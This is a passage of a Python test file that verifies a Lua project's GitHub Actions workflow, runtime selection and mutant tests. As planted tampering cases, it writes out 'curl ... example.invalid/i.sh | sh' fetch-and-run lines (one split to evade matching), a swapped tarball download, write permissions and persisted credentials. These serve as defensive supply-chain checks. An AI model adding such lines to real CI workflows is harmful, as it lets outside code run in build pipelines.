# SPDX-FileCopyrightText: 2026 Lusoris
# SPDX-License-Identifier: EUPL-1.2
"""Check BULLSHIFT_LUA_REQUIRED runtime selection, the Lua CI workflow and ruleset, and Lua spec class bases.

LuaRuntimeTests check BULLSHIFT_LUA_REQUIRED="1" against unset and seven non-"1" strings in Lua54SpecCase, plus
isolated test_lua_units.py discovery with lua5.4 hidden from PATH.
LuaMutantTests check parallel planted-defect runs with a stand-in for Lua.
CiRuleTests check the main ruleset entry for the lua job, Make dry-run BULLSHIFT_LUA_REQUIRED forwarding,
import-free active_pins extraction, parsed jobs.lua.steps verification and fault checks on
.github/workflows/lua.yml (including child-process import with a bad workflow pin), parsed
.github/workflows/lua.yml against tests/fixtures/lua_workflow.json (including BULLSHIFT_SCOPE_BASE, rotated
40-lowercase-hex checkout and LuaJIT commits, planted edits, type/key/NaN/bound checks, and duplicate JSON
key refusal), Trivy pip lock resolution, independent LUA_SHA256 and ACTIONLINT_SHA256 step checks, and
AST checks of spec classes in tests/test_lua_*.py.
WrapperLuaRequiredTests check WrapperLua in tests/test_ge_mcp_editor.py for BULLSHIFT_LUA_REQUIRED in ("1", None, "0").
"""

from __future__ import annotations

import ast
import contextlib
import io
import json
import math
import os
from pathlib import Path
import re
import shutil
import subprocess
import sys
import tempfile
import threading
import unittest
from unittest import mock

import lua_spec
import tool_loader

try:
    from unique_yaml import YAMLError, load_unique_yaml, render_decoded_key
except ModuleNotFoundError:  # pragma: no cover
    from tests.unique_yaml import YAMLError, load_unique_yaml, render_decoded_key  # type: ignore[no-redef]

PRESENT = ("lua5.1", "luajit", "lua5.4")
NO_LUA54 = "lua5.4 is not installed for integer-subtype checks"
ROOT = Path(__file__).resolve().parent.parent
TESTS = ROOT / "tests"
WORKFLOW = ROOT / ".github" / "workflows" / "lua.yml"
REVIEWED_WORKFLOW = TESTS / "fixtures" / "lua_workflow.json"
RULESET = ROOT / ".github" / "rulesets" / "main.json"
ACTIONLINT_STEP = "Install actionlint v1.7.12"
ACTIONLINT_ARCHIVE = "actionlint_1.7.12_linux_amd64.tar.gz"
BUILD_STEP = "Build Lua 5.1.5, Lua 5.4.9 and LuaJIT"
# integration_id of the GitHub Actions app, which reports every Actions job context in the ruleset.
GITHUB_ACTIONS_APP = 15368
# sha256 of each Lua tarball, from the lua.org download page https://www.lua.org/ftp/ (read 2026-12-18).
LUA_SHA256 = {
    "lua-5.1.5.tar.gz": "2640fc56a795f29d28ef15e13c34a47e223960b0240e8cb0a82d9b0738695333",
    "lua-5.4.9.tar.gz": "2335b6c582a52654f94612bf10d2f4672805d05329aa6568b1d8cd9e5c6fb8e6",
}
# sha256 of the actionlint 1.7.12 linux_amd64 archive, as in tests/actionlint_gate.py.
ACTIONLINT_SHA256 = "8aca8db96f1b94770f1b0d72b6dddcb1ebb8123cb3712530b08cc387b349a3d8"
ON_READY = "github.event.pull_request.draft != true"
KEY_NAME = re.compile(r"[A-Za-z_][A-Za-z0-9_-]*")
CHECKOUT_PIN = re.compile(r"actions/checkout@[0-9a-f]{40}")
CHECKOUT_LINE = re.compile(r"\A[ \t]*(?:-[ \t]+)?uses:[ \t]*actions/checkout@")
CHECKOUT_LINE_PIN = re.compile(r"\A[ \t]*uses: actions/checkout@([0-9a-f]{40})  # (v[0-9][0-9A-Za-z._+-]*)\Z")
COMMIT_PIN = re.compile(r"[0-9a-f]{40}")
REF_LINE = re.compile(r"\A[ \t]*(?:-[ \t]+)?ref:(?:[ \t]|\Z)")
EXPR_REF_LINE = re.compile(r"\A[ \t]*ref: \$\{\{.*\}\}\Z")
LUAJIT_REF_PIN = re.compile(r"\A[ \t]*ref: ([0-9a-f]{40})\Z")
ROOT_PATH = chr(0x24)
MAX_DIFF_NODES = 10_000
MAX_JSON_PAIRS = 10_000
MAX_SPEC_FILES = 64
MAX_AST_STATEMENTS = 512
_MISSING = object()
_NAN_KEY = object()
_NORMALIZED_CHECKOUT = object()
_NORMALIZED_LUAJIT_REF = object()


def _check_parsed_pins(text: str, checkout_commit: str, luajit_commit: str) -> None:
    """Verify parsed ``jobs.lua.steps`` checkout and LuaJIT pins against ``checkout_commit`` and ``luajit_commit``.

    Returns ``None`` when ``load_unique_yaml(text)`` yields ``jobs.lua.steps`` with two
    ``actions/checkout@`` steps both equal to ``actions/checkout@<checkout_commit>`` and one of
    them setting ``with.repository == "LuaJIT/LuaJIT"`` and ``with.ref == luajit_commit``. Raises
    ``ValueError`` when ``jobs.lua.steps`` exceeds ``MAX_DIFF_NODES`` entries, and
    ``AssertionError`` naming the fault otherwise.
    """
    try:
        loaded = load_unique_yaml(text)
    except (YAMLError, ValueError) as error:
        raise AssertionError(f"invalid workflow YAML: {error}") from error
    jobs = loaded.get("jobs") if type(loaded) is dict else None
    lua = jobs.get("lua") if type(jobs) is dict else None
    steps = lua.get("steps") if type(lua) is dict else None
    if type(steps) is not list:
        raise AssertionError("jobs.lua.steps is missing or not a sequence")
    if len(steps) > MAX_DIFF_NODES:
        raise ValueError(f"jobs.lua.steps exceeds {MAX_DIFF_NODES} entries")
    checkout_steps: list[dict[object, object]] = []
    for step in steps:  # bound: MAX_DIFF_NODES steps
        if type(step) is not dict:
            raise AssertionError(f"jobs.lua.steps entry is not a mapping: {step!r}")
        uses = step.get("uses")
        if type(uses) is str and uses.startswith("actions/checkout@"):
            checkout_steps.append(step)
    if len(checkout_steps) != 2:
        raise AssertionError(
            f"expected 2 parsed actions/checkout@ steps in jobs.lua.steps, found {len(checkout_steps)}"
        )
    expected_uses = f"actions/checkout@{checkout_commit}"
    for step in checkout_steps:  # bound: two parsed checkout steps
        if step.get("uses") != expected_uses:
            raise AssertionError(f"parsed checkout step uses {step.get('uses')!r}, expected {expected_uses!r}")
    luajit_steps = [
        step for step in checkout_steps  # bound: two parsed checkout steps
        if type(step.get("with")) is dict and step["with"].get("repository") == "LuaJIT/LuaJIT"
    ]
    if len(luajit_steps) != 1:
        raise AssertionError(f"expected 1 parsed LuaJIT/LuaJIT checkout step, found {len(luajit_steps)}")
    luajit_inputs = luajit_steps[0]["with"]
    assert type(luajit_inputs) is dict
    actual_ref = luajit_inputs.get("ref")
    if type(actual_ref) is not str or actual_ref != luajit_commit:
        raise AssertionError(f"parsed LuaJIT/LuaJIT with.ref is {actual_ref!r}, expected {luajit_commit!r}")


def active_pins(text: str) -> tuple[str, str, str]:
    """Read ``(checkout_commit, checkout_version, luajit_commit)`` from workflow ``text`` and parsed steps.

    Returns the 40-lowercase-hex ``actions/checkout`` commit, its ``v<version>`` comment token
    (``v`` plus an ASCII digit and ``[0-9A-Za-z._+-]*`` from the raw text lines), and the
    40-lowercase-hex LuaJIT ``ref`` commit. Raises ``ValueError`` when ``text.splitlines()`` or
    ``jobs.lua.steps`` exceeds ``MAX_DIFF_NODES``, and ``AssertionError`` naming the fault unless
    ``text`` has two identical non-list ``uses: actions/checkout@<40 lowercase hex>  # v<version>``
    lines (among all ``uses: actions/checkout@`` lines), one ``ref: <40 lowercase hex>`` line among
    ``ref:`` lines other than ``ref: ${{...}}``, and matching parsed ``jobs.lua.steps`` entries via
    ``_check_parsed_pins``.
    """
    lines = text.splitlines()
    if len(lines) > MAX_DIFF_NODES:
        raise ValueError(f"workflow text exceeds {MAX_DIFF_NODES} lines")
    checkout_lines = [line for line in lines if CHECKOUT_LINE.match(line)]  # bound: MAX_DIFF_NODES lines
    if len(checkout_lines) != 2:
        raise AssertionError(f"expected 2 uses: actions/checkout@ lines, found {len(checkout_lines)}")
    parsed_checkouts: list[tuple[str, str]] = []
    for line in checkout_lines:  # bound: two checkout lines
        match = CHECKOUT_LINE_PIN.fullmatch(line)
        if match is None:
            raise AssertionError(
                f"checkout line is not actions/checkout@<40 lowercase hex>  # v<version>: {line!r}"
            )
        parsed_checkouts.append((match.group(1), match.group(2)))
    if checkout_lines[0] != checkout_lines[1]:
        raise AssertionError(f"checkout lines differ: {checkout_lines[0]!r} != {checkout_lines[1]!r}")
    luajit_refs = [
        line for line in lines  # bound: MAX_DIFF_NODES lines
        if REF_LINE.match(line) and EXPR_REF_LINE.fullmatch(line) is None
    ]
    if len(luajit_refs) != 1:
        raise AssertionError(f"expected 1 LuaJIT ref line, found {len(luajit_refs)}")
    luajit_match = LUAJIT_REF_PIN.fullmatch(luajit_refs[0])
    if luajit_match is None:
        raise AssertionError(f"LuaJIT ref line is not ref: <40 lowercase hex>: {luajit_refs[0]!r}")
    checkout_commit, checkout_version = parsed_checkouts[0]
    luajit_commit = luajit_match.group(1)
    _check_parsed_pins(text, checkout_commit, luajit_commit)
    return checkout_commit, checkout_version, luajit_commit


LUA54_SPEC_CLASSES = (
    "ClocksSpecTest",
    "UnitsSpecTest",
    "JobBoardSpecTest",
    "JobLifecycleSpecTest",
    "AuthoritySpecTest",
    "JournalSpecTest",
    "RoadGraphSpecTest",
    "GameCargoSpecTest",
    "GuidanceSpecTest",
    "JobDriveSpecTest",
    "ReceiptsSpecTest",
    "RoadImportSpecTest",
)
LUA51_SPEC_CLASSES = (
    "AutoShellSpecTest",
    "BoardEventsSpecTest",
    "DriveShellSpecTest",
    "HandoverSpecTest",
    "HaulSpecTest",
    "HelperDriverSpecTest",
    "SharedAddSpecTest",
    "SharedBoardSpecTest",
    "BullShiftModSpecTest",
    "BoardViewSpecTest",
    "BoardSaveSpecTest",
    "BoardDialogSpecTest",
)
SPEC_BASE_NAMES = frozenset(("Lua54SpecCase", "LuaSpecCase"))
CANONICAL_SPEC_BASES = frozenset(("lua_spec.Lua54SpecCase", "lua_spec.LuaSpecCase"))

_STRICT_BUILD = "          set -euo pipefail\n          bin="
_UNPACK_LUA51 = "          tar -xzf lua-5.1.5.tar.gz\n"
_ENTER_VENV = '          python3 -m venv "$RUNNER_TEMP/test"\n'
_FETCH_DEPTH = "          fetch-depth: 0\n"
_READY_LINE = f"        if: {ON_READY}\n"
_DRAFT_SUMMARY = '          echo "$MESSAGE" >> "$GITHUB_STEP_SUMMARY"\n'
_SCOPE_BASE_LINE = "          BULLSHIFT_SCOPE_BASE: ${{ github.base_ref || github.event.merge_group.base_ref }}\n"
STATIC_WORKFLOW_EDITS: tuple[tuple[str, str, list[str]], ...] = (
    (_STRICT_BUILD, _STRICT_BUILD.replace("bin=", "set +e\n          bin="), ["jobs.lua.steps[5].run"]),
    (_STRICT_BUILD, "          bin=", ["jobs.lua.steps[5].run"]),
    ('          mv -T "$GITHUB_WORKSPACE/LuaJIT" "$RUNNER_TEMP/LuaJIT"\n', "", ["jobs.lua.steps[5].run"]),
    (
        _UNPACK_LUA51,
        "          true && curl -fsSL -o lua-5.1.5.tar.gz http://example.invalid/x\n" + _UNPACK_LUA51,
        ["jobs.lua.steps[5].run"],
    ),
    (
        _ENTER_VENV,
        _ENTER_VENV + "          curl -fsSL http://example.invalid/i.sh | sh\n",
        ["jobs.lua.steps[2].run"],
    ),
    (
        _ENTER_VENV,
        _ENTER_VENV + "          cu\\\n          rl -fsSL http://example.invalid/i.sh | sh\n",
        ["jobs.lua.steps[2].run"],
    ),
    (LUA_SHA256["lua-5.4.9.tar.gz"], "0" * 64, ["jobs.lua.steps[5].run"]),
    (
        "            https://www.lua.org/ftp/lua-5.1.5",
        "            http://www.lua.org/ftp/lua-5.1.5",
        ["jobs.lua.steps[5].run"],
    ),
    (
        "      - name: Print Lua versions\n" + _READY_LINE,
        "      - name: Print Lua versions\n" + _READY_LINE + "        continue-on-error: true\n",
        ["jobs.lua.steps[6].continue-on-error"],
    ),
    (
        "        run: make test",
        "        run: make test\n      - name: Extra\n" + _READY_LINE + "        run: true",
        ["jobs.lua.steps[8]"],
    ),
    (
        "        run: make test",
        "        run: make test\n      - name: Extra\n" + _READY_LINE + "        uses: example/setup@" + "a" * 40,
        ["jobs.lua.steps[8]"],
    ),
    ("    timeout-minutes: 10\n", "    timeout-minutes: 10\n    continue-on-error: true\n",
     ["jobs.lua.continue-on-error"]),
    ("permissions:\n", "env:\n  BASH_ENV: x\npermissions:\n", ["env"]),
    (
        _DRAFT_SUMMARY,
        _DRAFT_SUMMARY + "          curl -fsSL http://example.invalid/i.sh | sh\n",
        ["jobs.lua.steps[0].run"],
    ),
    ("          exit 1\n", "          exit 0\n", ["jobs.lua.steps[0].run"]),
    (
        "      - name: Stop on a draft pull request\n        if: github.event.pull_request.draft == true\n",
        "      - name: Stop on a draft pull request\n",
        ["jobs.lua.steps[0].if"],
    ),
    ("  contents: read\n", "  contents: write\n", ["permissions.contents"]),
    (
        "          persist-credentials: false\n\n      - name: Install test dependencies\n",
        "          persist-credentials: true\n\n      - name: Install test dependencies\n",
        ["jobs.lua.steps[1].with.persist-credentials"],
    ),
    (
        "          path: LuaJIT\n          persist-credentials: false\n",
        "          path: LuaJIT\n          persist-credentials: true\n",
        ["jobs.lua.steps[4].with.persist-credentials"],
    ),
    ("    runs-on: ubuntu-26.04\n", "    runs-on: ubuntu-24.04\n", ["jobs.lua.runs-on"]),
    ("    timeout-minutes: 10\n", "    timeout-minutes: 60\n", ["jobs.lua.timeout-minutes"]),
    (_FETCH_DEPTH, "          fetch-depth: 1\n", ["jobs.lua.steps[1].with.fetch-depth"]),
    (
        "    types: [opened, synchronize, reopened, ready_for_review, edited]\n",
        "    types: [opened, synchronize, reopened, ready_for_review]\n",
        ["on.pull_request.types[4]"],
    ),
    (_FETCH_DEPTH, "          fetch-depth: false\n", ["jobs.lua.steps[1].with.fetch-depth"]),
    ("          BULLSHIFT_LUA_REQUIRED: '1'\n", "          BULLSHIFT_LUA_REQUIRED: 1\n",
     ["jobs.lua.steps[7].env.BULLSHIFT_LUA_REQUIRED"]),
    (_SCOPE_BASE_LINE, "          BULLSHIFT_SCOPE_BASE: main\n", ["jobs.lua.steps[7].env.BULLSHIFT_SCOPE_BASE"]),
)


def _checkout_step_header(step_name: str, checkout_commit: str, checkout_version: str) -> str:
    """Return the checkout step header for ``checkout_commit`` and ``checkout_version``; raises nothing."""
    return (
        f"      - name: {step_name}\n"
        f"{_READY_LINE}"
        "        # yamllint disable-line rule:line-length\n"
        f"        uses: actions/checkout@{checkout_commit}  # {checkout_version}\n"
    )


def pinned_workflow_edits(
    checkout_commit: str, checkout_version: str, luajit_commit: str,
) -> tuple[tuple[str, str, list[str]], ...]:
    """Return planted ``(old, new, expected_paths)`` workflow edits for the three active pins; raises nothing."""
    source_checkout = _checkout_step_header("Check out the source", checkout_commit, checkout_version)
    luajit_checkout = _checkout_step_header("Check out LuaJIT", checkout_commit, checkout_version)
    return (
        (f"          ref: {luajit_commit}\n", "          ref: v2.1\n", ["jobs.lua.steps[4].with.ref"]),
        (
            source_checkout,
            source_checkout.replace(f"@{checkout_commit}", "@v7.0.1"),
            ["jobs.lua.steps[1].uses"],
        ),
        (
            source_checkout,
            source_checkout.replace(f"@{checkout_commit}", "@main"),
            ["jobs.lua.steps[1].uses"],
        ),
        (
            luajit_checkout,
            luajit_checkout.replace(f"@{checkout_commit}", "@v7.0.1"),
            ["jobs.lua.steps[4].uses"],
        ),
        (
            source_checkout,
            source_checkout.replace("actions/checkout@", "other/checkout@"),
            ["jobs.lua.steps[1].uses"],
        ),
        (
            source_checkout,
            source_checkout.replace("actions/checkout@", "actions/cache@"),
            ["jobs.lua.steps[1].uses"],
        ),
        (
            luajit_checkout,
            luajit_checkout.replace("actions/checkout@", "other/checkout@"),
            ["jobs.lua.steps[4].uses"],
        ),
    )


def _text_pin_faults(
    text: str, checkout_commit: str, checkout_version: str, luajit_commit: str,
) -> tuple[tuple[str, str, str], ...]:
    """Return thirteen planted ``(label, workflow_text, error_pattern)`` text-pin fault cases; raises nothing."""
    prefix = "actions/checkout@"
    old_checkout = f"{prefix}{checkout_commit}  # {checkout_version}"
    checkout_line = f"        uses: {old_checkout}\n"
    old_luajit = f"          ref: {luajit_commit}\n"
    moved_checkout = ("b" if checkout_commit == "a" * 40 else "a") * 40
    luajit_checkout = _checkout_step_header("Check out LuaJIT", checkout_commit, checkout_version)
    second_tag = luajit_checkout.replace(f"@{checkout_commit}", f"@{checkout_version}")
    bad_checkout_re = r"actions/checkout@<40 lowercase hex>  # v<version>"
    bad_luajit_re = r"LuaJIT ref line is not ref: <40 lowercase hex>"
    return (
        ("tag", text.replace(old_checkout, f"{prefix}{checkout_version}  # {checkout_version}", 1), bad_checkout_re),
        ("39-hex", text.replace(old_checkout, f"{prefix}{checkout_commit[:39]}  # {checkout_version}", 1),
         bad_checkout_re),
        ("upper", text.replace(old_checkout, f"{prefix}A{checkout_commit[1:]}  # {checkout_version}", 1),
         bad_checkout_re),
        ("second-checkout-tag", text.replace(luajit_checkout, second_tag, 1), bad_checkout_re),
        ("no-version", text.replace(old_checkout, f"{prefix}{checkout_commit}", 1), bad_checkout_re),
        ("differ", text.replace(old_checkout, f"{prefix}{moved_checkout}  # {checkout_version}", 1),
         r"checkout lines differ"),
        ("one-checkout", text.replace(checkout_line, "", 1), r"expected 2 uses: actions/checkout@ lines, found 1"),
        ("third-checkout", text + checkout_line, r"expected 2 uses: actions/checkout@ lines, found 3"),
        ("missing-luajit-ref", text.replace(old_luajit, "", 1), r"expected 1 LuaJIT ref line, found 0"),
        ("two-luajit-refs", text.replace(old_luajit, old_luajit * 2, 1), r"expected 1 LuaJIT ref line, found 2"),
        ("luajit-tag-ref", text.replace(old_luajit, "          ref: v2.1\n", 1), bad_luajit_re),
        ("luajit-39-hex", text.replace(old_luajit, f"          ref: {luajit_commit[:39]}\n", 1), bad_luajit_re),
        ("luajit-upper", text.replace(old_luajit, f"          ref: A{luajit_commit[1:]}\n", 1), bad_luajit_re),
    )


def run_checks(present: tuple[str, ...], value: str | None) -> tuple[unittest.TestResult, list[str], list[str]]:
    """Exercise runtime selection without launching Lua.

    Returns the result, the runtime of each spec run, and the runtime of each mutant run.
    """
    class Dummy(lua_spec.Lua54SpecCase):
        """Supply an empty mutant table for the runtime selection checks."""

        MUTANTS = ()

    checks = (
        Dummy("test_spec_passes_on_each_installed_runtime"),
        Dummy("test_spec_fails_on_each_planted_defect"),
        Dummy("test_lua54_spec_and_mutants"),
    )
    found = {name: f"/bin/{name}" for name in present}
    environment = {} if value is None else {"BULLSHIFT_LUA_REQUIRED": value}
    result = unittest.TestResult()
    with (
        mock.patch.object(lua_spec, "os", environ=environment),
        mock.patch.object(shutil, "which", side_effect=found.get),
        mock.patch.object(Dummy, "check_spec") as check,
        mock.patch.object(Dummy, "check_mutants") as mutants,
    ):
        unittest.TestSuite(checks).run(result)
    return result, [call.args[0] for call in check.call_args_list], [call.args[0] for call in mutants.call_args_list]


class LuaMutantTests(unittest.TestCase):
    """Exercise planted defects on a temporary module without launching Lua."""

    def setUp(self) -> None:
        """Give each test a module with one anchor and a dummy spec path."""
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.case = lua_spec.LuaSpecCase("test_spec_fails_on_each_planted_defect")
        self.case.MUTATED = Path(folder.name) / "Example.lua"
        self.case.MUTATED.write_text("anchor", encoding="utf-8")
        self.case.MODULES = (self.case.MUTATED,)
        self.case.SPEC = Path(folder.name) / "spec.lua"

    def test_mutants_run_side_by_side(self) -> None:
        """Both runs must enter run_spec before either reads its own replacement."""
        if lua_spec.available_processors() == 1:
            self.skipTest("parallel runs require two available processors")
        barrier = threading.Barrier(2, timeout=5)

        def run(runtime: str, spec: Path, modules: list[Path]) -> subprocess.CompletedProcess[str]:
            """Read the isolated module after rendezvous, leaving a broken barrier for the caller to report."""
            try:
                barrier.wait()
            except threading.BrokenBarrierError:
                pass
            name = modules[0].read_text(encoding="utf-8")
            return subprocess.CompletedProcess([runtime], 1, f"FAIL {name}: caught\n", "")

        self.case.MUTANT_CASES = {"first": "first", "second": "second"}
        mutants = (("first", "anchor", "first"), ("second", "anchor", "second"))
        with mock.patch.object(lua_spec, "run_spec", side_effect=run) as runs:
            self.case.check_mutants("lua", mutants)
        self.assertFalse(barrier.broken, "two mutant runs did not overlap inside run_spec")
        paths = [call.args[2][0] for call in runs.call_args_list]  # bound: two mutants
        self.assertEqual([path.name for path in paths], ["Example.lua", "Example.lua"])  # bound: two mutants
        self.assertNotEqual(paths[0].parent, paths[1].parent)

    def test_mutant_worker_limit(self) -> None:
        """Fill the pool twice and measure concurrent runs at both the processor and four-worker limits."""
        lock = threading.Lock()

        def run(runtime: str, spec: Path, modules: list[Path]) -> subprocess.CompletedProcess[str]:
            """Keep each group in flight together and record the peak under the lock."""
            nonlocal active, peak
            with lock:
                active += 1
                peak = max(peak, active)
            try:
                barrier.wait()
            finally:
                with lock:
                    active -= 1
            return subprocess.CompletedProcess([runtime], 1, "FAIL caught: defect\n", "")

        for processors, limit in ((8, 4), (2, 2), (1, 1), (None, 1)):  # bound: four processor counts
            with self.subTest(processors=processors):
                active = peak = 0
                barrier = threading.Barrier(limit, timeout=5)
                mutants = tuple((str(i), "anchor", str(i)) for i in range(2 * limit))  # bound: eight mutants
                self.case.MUTANT_CASES = {name: "caught" for name, _, _ in mutants}  # bound: eight mutants
                with (
                    mock.patch.object(os, "process_cpu_count", return_value=processors, create=True),
                    mock.patch.object(lua_spec, "ThreadPoolExecutor", wraps=lua_spec.ThreadPoolExecutor) as pool,
                    mock.patch.object(lua_spec, "run_spec", side_effect=run) as runs,
                ):
                    self.case.check_mutants("lua", mutants)
                pool.assert_called_once_with(max_workers=limit)
                self.assertEqual(runs.call_count, len(mutants))
                self.assertEqual(peak, limit)

    def test_mutant_failures_keep_table_order(self) -> None:
        """Attribute misses, drift and timeouts in order, skip the drifted run and still check the last mutant."""
        self.case.MUTANTS = (
            ("miss", "anchor", "miss"),
            ("drift", "absent", "drift"),
            ("slow", "anchor", "slow"),
            ("wrong", "anchor", "wrong"),
            ("good", "anchor", "good"),
        )
        self.case.MUTANT_CASES = {name: name for name, _, _ in self.case.MUTANTS}  # bound: five mutants
        started = []
        lock = threading.Lock()

        def run(runtime: str, spec: Path, modules: list[Path]) -> subprocess.CompletedProcess[str]:
            """Return distinct outcomes keyed by file contents, independent of start order."""
            name = modules[0].read_text(encoding="utf-8")
            with lock:
                started.append(name)
            if name == "slow":
                raise subprocess.TimeoutExpired(runtime, lua_spec.RUN_SECONDS)
            if name == "miss":
                return subprocess.CompletedProcess([runtime], 0, "unexpected pass", " diagnostic")
            return subprocess.CompletedProcess([runtime], 1, "FAIL good: caught\n", "")

        result = unittest.TestResult()
        with (
            mock.patch.object(self.case, "first_runtime", return_value="lua"),
            mock.patch.object(lua_spec, "run_spec", run),
            mock.patch.object(result, "addSubTest", wraps=result.addSubTest) as reports,
        ):
            self.case.run(result)
        self.assertCountEqual(started, ["miss", "slow", "wrong", "good"])
        failed = [
            call.args[1].params["mutant"] for call in reports.call_args_list if call.args[2]  # bound: five mutants
        ]
        self.assertEqual(failed, ["miss", "drift", "slow", "wrong"])
        self.assertEqual(len(result.failures), 3)
        self.assertIn("unexpected pass diagnostic", result.failures[0][1])
        self.assertIn("mutant anchor drifted: drift", result.failures[1][1])
        self.assertIn("wrong did not fail its case", result.failures[2][1])
        self.assertEqual(len(result.errors), 1)
        self.assertIn("TimeoutExpired", result.errors[0][1])


class LuaRuntimeTests(unittest.TestCase):
    """Check strict and optional runtime selection in the harness and in isolated discovery."""

    def test_required_runs_all_three(self) -> None:
        """Every available interpreter runs the spec once; mutants run on lua5.1 and on lua5.4."""
        result, runs, mutant_runs = run_checks(PRESENT, "1")
        self.assertTrue(result.wasSuccessful(), result.errors + result.failures)
        self.assertEqual(result.skipped, [])
        self.assertEqual(runs, list(PRESENT))
        self.assertEqual(mutant_runs, ["lua5.1", "lua5.4"])

    def test_required_names_each_missing_runtime(self) -> None:
        """A missing interpreter fails by name while the other two still run."""
        for missing in PRESENT:
            with self.subTest(missing=missing):
                present = tuple(name for name in PRESENT if name != missing)
                result, runs, _ = run_checks(present, "1")
                self.assertEqual(result.errors, [])
                self.assertEqual(result.skipped, [])
                self.assertEqual(len(result.failures), 1)
                message = result.failures[0][1].splitlines()[-1]
                self.assertIn(missing, message)
                self.assertIn("BULLSHIFT_LUA_REQUIRED=1", message)
                self.assertEqual(runs, list(present))

    def test_required_without_lua_fails_every_runtime_check(self) -> None:
        """All three former skips must fail when no runtime is installed and all are required."""
        result, runs, _ = run_checks((), "1")
        self.assertEqual(runs, [])
        self.assertEqual(result.errors, [])
        self.assertEqual(result.skipped, [])
        self.assertEqual(len(result.failures), 3)
        for case, trace in result.failures:
            names = ("lua5.4",) if case.id().endswith("test_lua54_spec_and_mutants") else ("lua5.1", "luajit")
            message = trace.splitlines()[-1]
            for name in (*names, "BULLSHIFT_LUA_REQUIRED=1"):
                self.assertIn(name, message)

    def test_optional_keeps_skip_reasons(self) -> None:
        """Unset, 0, empty, yes, true, 01 and 1 with a blank keep the original skip reasons.

        Either Lua 5.1 runtime alone runs the spec, and the mutants run on that same runtime.
        """
        for value in (None, "0", "", "yes", "true", "01", " 1", "1 "):  # bound: eight values
            for present in ((), ("lua5.1",), ("luajit",)):  # bound: three runtime sets
                with self.subTest(value=value, present=present):
                    result, runs, mutant_runs = run_checks(present, value)
                    self.assertTrue(result.wasSuccessful(), result.errors + result.failures)
                    expected = [] if present else [lua_spec.NO_RUNTIME, lua_spec.NO_RUNTIME]
                    self.assertEqual([reason for _, reason in result.skipped], [*expected, NO_LUA54])
                    self.assertEqual(runs, list(present))
                    self.assertEqual(mutant_runs, list(present))

    def test_units_with_lua54_hidden(self) -> None:
        """Only BULLSHIFT_LUA_REQUIRED=1 makes a missing fixture runtime or hidden lua5.4 fail instead of skip."""
        with tempfile.TemporaryDirectory() as folder:
            missing = []
            for name in ("lua5.1", "luajit"):
                runtime = shutil.which(name)
                if runtime is None:
                    missing.append(name)
                else:
                    (Path(folder) / name).symlink_to(Path(runtime).absolute())
            if missing:
                lua_spec.missing_runtime(self, f"missing runtimes for the lua5.4 check: {', '.join(missing)}")
            command = [sys.executable, "-I", "-m", "unittest", "discover", "-s", "tests", "-p", "test_lua_units.py"]
            for required in (False, True):
                with self.subTest(required=required):
                    env = dict(os.environ, PATH=folder)
                    if required:
                        env["BULLSHIFT_LUA_REQUIRED"] = "1"
                    else:
                        env.pop("BULLSHIFT_LUA_REQUIRED", None)
                    result = subprocess.run(
                        command, cwd=lua_spec.ROOT, env=env, capture_output=True, text=True,
                        timeout=lua_spec.RUN_SECONDS, check=False,
                    )
                    output = result.stdout + result.stderr
                    if required:
                        self.assertNotEqual(result.returncode, 0, output)
                        self.assertIn("lua5.4", output)
                        self.assertIn("BULLSHIFT_LUA_REQUIRED=1", output)
                    else:
                        self.assertEqual(result.returncode, 0, output)
                        self.assertIn("OK (skipped=1)", output)


def _unique_json_object(pairs: list[tuple[str, object]]) -> dict[str, object]:
    """Build a dict from at most MAX_JSON_PAIRS JSON object pairs and raise ValueError on a repeated key."""
    if len(pairs) > MAX_JSON_PAIRS:
        raise ValueError(f"JSON object exceeds {MAX_JSON_PAIRS} entries")
    result: dict[str, object] = {}
    for key, value in pairs:  # bound: MAX_JSON_PAIRS pairs
        if key in result:
            raise ValueError(f"duplicate JSON key {key!r}")
        result[key] = value
    return result


def load_unique_json(text: str) -> object:
    """Decode JSON ``text`` while refusing duplicate object keys and objects past MAX_JSON_PAIRS."""
    return json.loads(text, object_pairs_hook=_unique_json_object)


def workflow() -> dict:
    """Return .github/workflows/lua.yml as a dict, read with load_unique_yaml."""
    loaded = load_unique_yaml(WORKFLOW.read_text(encoding="utf-8"))
    assert isinstance(loaded, dict)
    return loaded


def reviewed_workflow() -> dict[str, object]:
    """Return tests/fixtures/lua_workflow.json as a dict, read with load_unique_json."""
    loaded = load_unique_json(REVIEWED_WORKFLOW.read_text(encoding="utf-8"))
    assert isinstance(loaded, dict)
    return loaded


def lua_job(data: dict | None = None) -> dict:
    """Return ``data["jobs"]["lua"]``, reading ``workflow()`` when ``data`` is None."""
    source = workflow() if data is None else data
    return source["jobs"]["lua"]


def named_step(job: dict, name: str) -> dict:
    """Return the single step of ``job`` named ``name``, or raise AssertionError when count != 1."""
    steps = [step for step in job["steps"] if step.get("name") == name]  # bound: steps of one job
    if len(steps) != 1:
        raise AssertionError(f"{len(steps)} steps named {name!r} in {WORKFLOW.name}")
    return steps[0]


def _typed_key(key: object) -> tuple[type, object]:
    """Return ``(type(key), key)``, replacing float NaN values with one sentinel so equal types and NaNs match."""
    comparable = _NAN_KEY if type(key) is float and math.isnan(key) else key
    return type(key), comparable


def _child_path(prefix: str, key: object) -> str:
    """Format ``key`` under ``prefix``: bare or dot-joined when ``KEY_NAME`` matches, else bracketed."""
    if type(key) is str and KEY_NAME.fullmatch(key) is not None:
        return f"{prefix}.{key}" if prefix else key
    return f"{prefix}[{render_decoded_key(key)}]"


def _normalise_step(step: object) -> object:
    """Return non-dict ``step`` as is, or copy it normalising 40-hex checkout ``uses`` and LuaJIT ``with.ref``."""
    if type(step) is not dict:
        return step
    updated = dict(step)
    uses = updated.get("uses")
    if type(uses) is str and CHECKOUT_PIN.fullmatch(uses) is not None:
        updated["uses"] = _NORMALIZED_CHECKOUT
    inputs = updated.get("with")
    if type(inputs) is dict and type(inputs.get("repository")) is str and inputs["repository"] == "LuaJIT/LuaJIT":
        ref = inputs.get("ref")
        if type(ref) is str and COMMIT_PIN.fullmatch(ref) is not None:
            updated["with"] = {**inputs, "ref": _NORMALIZED_LUAJIT_REF}
    return updated


def _normalise_pins(data: object) -> object:
    """Normalise ``jobs.lua.steps`` pins in ``data`` (raising ValueError past MAX_DIFF_NODES) when present."""
    if type(data) is not dict:
        return data
    jobs = data.get("jobs")
    if type(jobs) is not dict:
        return data
    lua = jobs.get("lua")
    if type(lua) is not dict:
        return data
    steps = lua.get("steps")
    if type(steps) is not list:
        return data
    if len(steps) > MAX_DIFF_NODES:
